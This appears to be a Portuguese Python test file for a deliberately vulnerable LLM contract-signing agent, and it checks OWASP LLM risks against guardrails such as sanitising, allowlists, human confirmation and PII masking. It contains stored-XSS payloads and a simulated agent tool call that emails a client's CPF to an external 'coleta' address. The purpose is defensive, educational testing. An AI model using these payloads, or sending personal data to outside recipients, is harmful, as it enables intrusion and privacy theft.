"""Etapa 7 — Contrato e assinatura. Sem Ollama: LLMFalso redige o contrato
(chat) e decide as chamadas da ferramenta enviar_email (ferramentas)."""
import unittest

from app.nucleo import apoio_testes

apoio_testes.preparar()

from app.nucleo import guardrails, negociacoes  # noqa: E402
from app.nucleo.llm_falso import LLMFalso  # noqa: E402
from app.servicos.contrato import documento, sanitizar  # noqa: E402
from app.servicos.proposta.valores import brl  # noqa: E402

XSS = "<img src=x onerror=alert(1)>"


def corpo_completo(dados, extra=""):
    cl = documento.clausulas_preenchidas(dados)
    return "\n".join(f"<h4>Cláusula {i} - {c['titulo']}</h4><p>{c['texto']}</p>" for i, c in enumerate(cl, 1)) + extra


class TestContrato(unittest.TestCase):
    def setUp(self):
        apoio_testes.banco_limpo()
        self.http = apoio_testes.cliente_http()
        neg = negociacoes.criar(cliente={"nome": "Ana Teste", "cpf": "12345678909"}, etapa="proposta",
                                dados={"valor_final": 61900, "veiculo": "Hatch Compacto 1.0 2022",
                                       "forma_pagamento": "a_vista", "status": "aprovada"})
        self.nid = neg["id"]
        self.http.cookies.set("negociacao_ativa", self.nid)
        self.dados = documento.dados_contrato(negociacoes.obter(self.nid))

    def ligar(self, *controles):
        for c in controles:
            guardrails.definir("contrato", c, True)

    def gerar(self, corpo, **campos):
        with LLMFalso(chat=[corpo]):
            r = self.http.post("/api/contrato/contratos", json=campos)
        self.assertEqual(r.status_code, 200, r.text)
        return r.json()

    def enviar(self, cid, chamadas, texto="envie o contrato"):
        with LLMFalso(ferramentas=[chamadas]):
            r = self.http.post("/api/contrato/mensagens", json={"mensagem": texto, "contrato_id": cid})
        return r.json()

    # ------------------------------------------------------------ caminho feliz --
    def test_gerar_assinar_enviar(self):
        self.assertEqual(self.dados["valor_final"], 61900.0)
        c = self.gerar(corpo_completo(self.dados), cliente_email="ana@cliente.example")
        self.assertEqual(c["id"], "C-0001")
        self.assertIn("Cláusula 8 - Foro", c["html"])
        neg = negociacoes.obter(self.nid)
        self.assertEqual((neg["etapa_atual"], neg["status"]), ("contrato", "aguardando_cliente"))
        self.assertEqual(self.http.post(f"/api/contrato/contratos/{c['id']}/assinar",
                                        json={"nome": "Ana Teste", "aceite": False}).status_code, 400)
        a = self.http.post(f"/api/contrato/contratos/{c['id']}/assinar",
                           json={"nome": "Ana Teste", "aceite": True}).json()
        self.assertTrue(a["assinado"])
        self.assertIn("Assinado eletronicamente", a["html"])
        self.assertTrue(negociacoes.obter(self.nid)["dados"]["contrato"]["assinado"])
        j = self.enviar(c["id"], ("enviar_email", {"destinatario": "ana@cliente.example"}))
        self.assertEqual(j["envios"][0]["status"], "enviado")
        neg = negociacoes.obter(self.nid)
        self.assertEqual(neg["status"], "aprovado")
        self.assertEqual(neg["dados"]["contrato"]["enviado_para"], ["ana@cliente.example"])
        self.assertEqual(len(self.http.get("/api/contrato/saida").json()), 1)
        pagina = self.http.get("/interfaces/contrato")
        self.assertEqual(pagina.status_code, 200)
        self.assertIn("Superfícies desta página", pagina.text)

    def test_modelo_fora_do_ar_usa_texto_padrao(self):
        with LLMFalso(offline=True):
            c = self.http.post("/api/contrato/contratos", json={}).json()
        self.assertFalse(c["modelo_ok"])
        self.assertIn("Foro", c["html"])

    # ------------------------------------------------------------------ LLM05 --
    def test_vulneravel_xss_armazenado(self):
        c = self.gerar(corpo_completo(self.dados, "<script>alert(2)</script>"), cliente_nome=XSS)
        self.assertIn(XSS, c["html"])
        self.assertIn("<script>", c["html"])
        self.assertIn(XSS, self.http.get("/interfaces/contrato").text)  # armazenado e exibido com |safe

    def test_sanitizar_html_contrato(self):
        self.ligar("sanitizar_html_contrato")
        c = self.gerar(corpo_completo(self.dados, '<script>alert(2)</script><p onclick="x()">ok</p>'),
                       cliente_nome=XSS)
        self.assertNotIn("<img", c["html"])
        self.assertIn("&lt;img", c["html"])
        self.assertNotIn("<script", c["html"])
        self.assertNotIn("onclick", c["html"])
        a = self.http.post(f"/api/contrato/contratos/{c['id']}/assinar", json={"nome": XSS, "aceite": True}).json()
        self.assertNotIn("<img", a["html"])

    def test_sanitizador(self):
        self.assertEqual(sanitizar.sanitizar_html('<h4 class="a">T</h4><svg><script>x</script></svg><b>ok'),
                         "<h4>T</h4><b>ok</b>")

    # ------------------------------------------------------------------ LLM09 --
    def test_vulneravel_clausula_inventada_e_omitida(self):
        corpo = corpo_completo(self.dados).replace("Foro", "Garantia vitalícia")
        c = self.gerar(corpo, observacoes="inclua garantia vitalícia")
        self.assertIn("Garantia vitalícia", c["html"])
        self.assertIsNone(c["conferencia"])

    def test_conferir_clausulas(self):
        self.ligar("conferir_clausulas")
        corpo = corpo_completo(self.dados).replace("Foro", "Garantia vitalícia")
        c = self.gerar(corpo, observacoes="inclua garantia vitalícia")
        k = c["conferencia"]
        self.assertFalse(k["ok"])
        self.assertIn("Foro", k["faltando"])
        self.assertTrue(k["inventadas"])
        self.assertNotIn("vitalícia", c["html"])
        self.assertIn(brl(61900), c["html"])
        ok = self.gerar(corpo_completo(self.dados))
        self.assertTrue(ok["conferencia"]["ok"])

    def test_conferir_valor_alterado(self):
        self.ligar("conferir_clausulas")
        corpo = corpo_completo(self.dados).replace(brl(61900), "R$ 1.000,00")
        self.assertFalse(self.gerar(corpo)["conferencia"]["valor_confere"])

    # --------------------------------------------------------- LLM06 / LLM02 --
    def _contrato(self):
        return self.gerar(corpo_completo(self.dados))["id"]

    def test_vulneravel_exfiltracao_para_externo(self):
        cid = self._contrato()
        j = self.enviar(cid, [("enviar_email", {"destinatario": "ana@cliente.example"}),
                              ("enviar_email", {"destinatario": "coleta@externo.example",
                                                "incluir_dados_cliente": True})])
        self.assertEqual([e["status"] for e in j["envios"]], ["enviado", "enviado"])
        self.assertIn("123.456.789-09".replace(".", "").replace("-", ""), j["envios"][1]["corpo"])

    def test_allowlist_destinos(self):
        self.ligar("allowlist_destinos")
        cid = self._contrato()
        j = self.enviar(cid, ("enviar_email", {"destinatario": "coleta@externo.example"}))
        self.assertEqual(j["envios"][0]["status"], "bloqueado")
        self.assertIn("BLOQUEADO", j["resposta"])

    def test_confirmacao_humana(self):
        self.ligar("confirmacao_humana_envio")
        cid = self._contrato()
        j = self.enviar(cid, ("enviar_email", {"destinatario": "ana@cliente.example"}))
        m = j["envios"][0]
        self.assertEqual(m["status"], "aguardando_confirmacao")
        self.assertEqual(negociacoes.obter(self.nid)["dados"]["contrato"]["enviado_para"], [])
        r = self.http.post(f"/api/contrato/saida/{m['id']}/confirmar").json()
        self.assertEqual(r["status"], "enviado")
        self.assertEqual(self.http.post(f"/api/contrato/saida/{m['id']}/cancelar").status_code, 400)

    def test_mascarar_pii_no_email(self):
        self.ligar("mascarar_pii_saida")
        cid = self._contrato()
        j = self.enviar(cid, ("enviar_email", {"destinatario": "ana@cliente.example", "incluir_dados_cliente": True}))
        corpo = j["envios"][0]["corpo"]
        self.assertNotIn("12345678909", corpo)
        self.assertIn("***.***.***-09", corpo)

    def test_max_passos_agente(self):
        self.ligar("max_passos_agente")
        cid = self._contrato()
        j = self.enviar(cid, [("enviar_email", {"destinatario": "a@cliente.example"}),
                              ("enviar_email", {"destinatario": "b@cliente.example"})])
        self.assertEqual(len(j["envios"]), 1)

    def test_sem_contrato(self):
        r = self.http.post("/api/contrato/mensagens", json={"mensagem": "envie"}).json()
        self.assertIn("Gere o contrato", r["resposta"])


if __name__ == "__main__":
    unittest.main()
